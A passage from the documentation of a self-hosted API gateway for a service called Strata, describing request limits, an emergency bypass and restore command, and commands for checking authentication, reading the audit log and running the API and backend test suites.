  256 connections per address. Bodies: 64 MiB on conversation routes, 1 MiB elsewhere, and at most 512 MiB held in memory (until a body has been
  passed to Strata, including while it waits in a hold)
  at once (503 beyond it); a body with an absurd number of JSON values gets a 413 before it is parsed.
- **Emergency:** `outcrop gateway bypass` stops the gateway and restarts Strata on the LAN at port 8080 with one new emergency
  token as its key (printed once), plus the local-tools token. Per-token rules, open mode and the request log are off until
  `outcrop gateway restore`.

## Checking it

- `outcrop auth` shows the mode and the last 7 days' requests refused, sent without a token, or let in on a token beside
  a key that is no token, by address (an IPv6 /64 as one), as the console's Access page does.
- `outcrop audit` prints the audit log: token changes, opening and closing, switches.
- `python3 bench/apitest.py --host 192.168.1.20 --key TOKEN` (17 checks; the app a request is recorded as only on the
  server itself) and `--no-key` (every check refused but `/health`'s). `--self-revoke TOKEN2` also checks that a token
  revokes itself, by revoking TOKEN2: a second token made for it, never TOKEN.
- `cd console && uv run pytest` runs the backend's tests (about 290), among them the refusals above, revocation timing,
  rotation grace, expiry, open-mode limits and expiry, the token-less option, cancellation on hang-up, the fetcher's
  refusals, and the fixes from a security review.
